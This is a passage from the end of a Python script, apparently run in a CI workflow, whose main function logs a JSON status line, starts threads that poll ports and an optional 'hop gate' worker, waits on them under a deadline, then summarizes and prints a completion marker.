        "out": OUT_JSONL, "pool": info, "keys_override": list(KEYS_OVERRIDE),
        "key_types": list(KEY_TYPES), "runner": os.environ.get("RUNNER_NAME"),
        "workflow": os.environ.get("GITHUB_WORKFLOW"), "ts": utc()},
        ensure_ascii=False), flush=True)

    threads = [threading.Thread(target=port_poller, args=(p,), daemon=True)
               for p in PORT_POLL]
    if HOP_GATE:
        threads.append(threading.Thread(target=hop_gate_worker, daemon=True))
    for t in threads:
        t.start()
    try:
        for t in threads:
            t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 10))
    finally:
        _stop.set()
    summarize()
    print("I9929_DONE", flush=True)


if __name__ == "__main__":
    main()
